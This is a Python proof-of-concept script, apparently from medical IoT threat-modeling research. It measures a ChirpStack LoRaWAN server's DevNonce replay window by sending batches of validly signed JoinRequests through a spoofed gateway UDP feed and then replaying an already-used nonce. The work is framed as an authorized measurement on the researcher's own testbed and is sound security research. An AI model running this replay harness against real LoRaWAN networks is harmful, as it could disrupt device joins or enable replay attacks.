#!/usr/bin/env python3
"""
LoRaWAN DevNonce Window Measurement — Proof of Concept
=======================================================
Part of: Cross-Layer Threat Modeling of a BLE + LoRaWAN Medical IoT Wearable
Goal   : Measure how many past DevNonces ChirpStack retains before a
         previously-rejected nonce becomes replayable again (1.0.3 replay window).
Target : Own testbed (RAK4630 + SenseCAP M2 + ChirpStack). Authorized only.

METHOD:
  1. Choose a target nonce the server has already seen (rejected).
  2. Flush the window with N fresh, VALIDLY-SIGNED JoinRequests
     (valid MIC required, else the server never records them).
  3. Replay the target nonce.
  4. Read the outcome. Ramp N (5,10,20,50,...) until the target is
     accepted — that N brackets the window size.

NOTE: This measures a bounded-window property on the researcher's own
server. It does not break any cryptography; step 2 requires the AppKey.

>>> BEFORE RUNNING: fill in the CONFIGURATION block with YOUR OWN testbed
    values. Never commit real keys or identifiers to a public repo.
"""

import socket
import struct
import json
import base64
import random
import time
from Crypto.Hash import CMAC
from Crypto.Cipher import AES

# ============================================================
# CONFIGURATION  — fill in with YOUR OWN testbed values
# ============================================================
CHIRPSTACK_HOST = "YOUR_SERVER_IP"   # network server / gateway IP (e.g. 127.0.0.1)
CHIRPSTACK_UDP  = 1700

GATEWAY_EUI = bytes.fromhex("0000000000000000")   # REPLACE: your gateway EUI
JOIN_EUI    = bytes.fromhex("0000000000000000")   # REPLACE: your JoinEUI
DEV_EUI     = bytes.fromhex("0000000000000000")   # REPLACE: your DevEUI
APP_KEY     = bytes.fromhex("00000000000000000000000000000000")  # REPLACE: your device AppKey (never commit a real key)

# Target nonce already seen/rejected by the server — REPLACE with your own
TARGET_NONCE = 0

# Ramp schedule for the flush batch size
RAMP_SCHEDULE = [5, 10, 20, 50, 100, 200]

# Delay between individual sends (seconds) — let the server process each
SEND_GAP   = 0.4
# Pause after a flush batch before replaying the target
SETTLE_GAP = 3.0

FREQUENCY = 868.3
SF_BW     = "SF7BW125"
RSSI      = -106
SNR       = 10.2

# ============================================================
# FRAME / MIC HELPERS
# ============================================================

def join_request_mic(app_key, join_eui, dev_eui, dev_nonce):
    msg = (bytes([0x00]) + join_eui[::-1] + dev_eui[::-1]
           + struct.pack("<H", dev_nonce))
    c = CMAC.new(app_key, ciphermod=AES)
    c.update(msg)
    return c.digest()[:4]


def build_frame(join_eui, dev_eui, dev_nonce, mic):
    return (bytes([0x00]) + join_eui[::-1] + dev_eui[::-1]
            + struct.pack("<H", dev_nonce) + mic)


def build_push_data(gw_eui, phy):
    rxpk = json.dumps({"rxpk": [{
        "time": time.strftime("%Y-%m-%dT%H:%M:%S.000000Z", time.gmtime()),
        "tmst": random.randint(1_000_000, 4_000_000_000),
        "freq": FREQUENCY, "chan": 1, "rfch": 1, "stat": 1,
        "modu": "LORA", "datr": SF_BW, "codr": "4/5",
        "lsnr": SNR, "rssi": RSSI, "size": len(phy),
        "data": base64.b64encode(phy).decode()
    }]}).encode()
    header = bytes([0x02]) + random.randbytes(2) + bytes([0x00]) + gw_eui
    return header + rxpk


def send_join(dev_nonce, sock, label=""):
    """Send one validly-signed JoinRequest. Returns True if PUSH_ACK seen."""
    mic   = join_request_mic(APP_KEY, JOIN_EUI, DEV_EUI, dev_nonce)
    frame = build_frame(JOIN_EUI, DEV_EUI, dev_nonce, mic)
    pkt   = build_push_data(GATEWAY_EUI, frame)
    sock.sendto(pkt, (CHIRPSTACK_HOST, CHIRPSTACK_UDP))
    if label:
        print(f"    {label}  nonce={dev_nonce}")
    try:
        resp, _ = sock.recvfrom(64)
        return len(resp) >= 4 and resp[3] == 0x01
    except socket.timeout:
        return False


# ============================================================
# THE MEASUREMENT
# ============================================================

def measure_window():
    print("=" * 62)
    print("  DevNonce Replay-Window Measurement")
    print("  Own testbed | Ramps flush size to find the boundary")
    print("=" * 62)
    print(f"  Target nonce (already seen): {TARGET_NONCE}")
    print(f"  Ramp schedule: {RAMP_SCHEDULE}")
    print()
    print("  HOW TO READ THIS:")
    print("  Watch ChirpStack -> device -> Events after each round.")
    print("  If the target replay logs a JoinAccept (not 'DevNonce already")
    print("  used'), the window is <= that round's N. That brackets the size.")
    print("=" * 62)

    used_flush_nonces = set()

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(2)

        for rnd, N in enumerate(RAMP_SCHEDULE, 1):
            print(f"\n{'-'*62}")
            print(f"  ROUND {rnd} — flush window with N = {N} fresh nonces")
            print(f"{'-'*62}")

            # Step 1: flush with N fresh, validly-signed nonces
            sent = 0
            while sent < N:
                fn = random.randint(1, 65535)
                # avoid collisions with target or earlier flush nonces
                if fn == TARGET_NONCE or fn in used_flush_nonces:
                    continue
                used_flush_nonces.add(fn)
                ok = send_join(fn, s)
                sent += 1
                if sent % 10 == 0 or sent == N:
                    print(f"    flushed {sent}/{N} "
                          f"({'ACK' if ok else 'no-ack'})")
                time.sleep(SEND_GAP)

            # Step 2: settle, then replay the target
            print(f"    [*] settle {SETTLE_GAP}s, then replay target "
                  f"{TARGET_NONCE}...")
            time.sleep(SETTLE_GAP)

            # The replay is a faithful, correctly-signed repeat: the MIC is
            # recomputed here from the AppKey for the target nonce.
            send_join(TARGET_NONCE, s, label="  >> REPLAY target")

            print(f"\n  >>> CHECK ChirpStack Events now.")
            print(f"      Total distinct fresh nonces sent so far: "
                  f"{len(used_flush_nonces)}")
            print(f"      If target ACCEPTED -> window <= {N} "
                  f"(cumulative {len(used_flush_nonces)}). Stop and record.")
            print(f"      If REJECTED ('already used') -> window > that; "
                  f"continue to next round.")

            input("\n  Press ENTER after checking Events to run next round "
                  "(Ctrl+C to stop)... ")

    print("\n" + "=" * 62)
    print("  Measurement complete (or stopped).")
    print("  Record: the round where the target was first ACCEPTED gives")
    print("  the upper bound on the server's DevNonce tracking window.")
    print("=" * 62)


if __name__ == "__main__":
    measure_window()
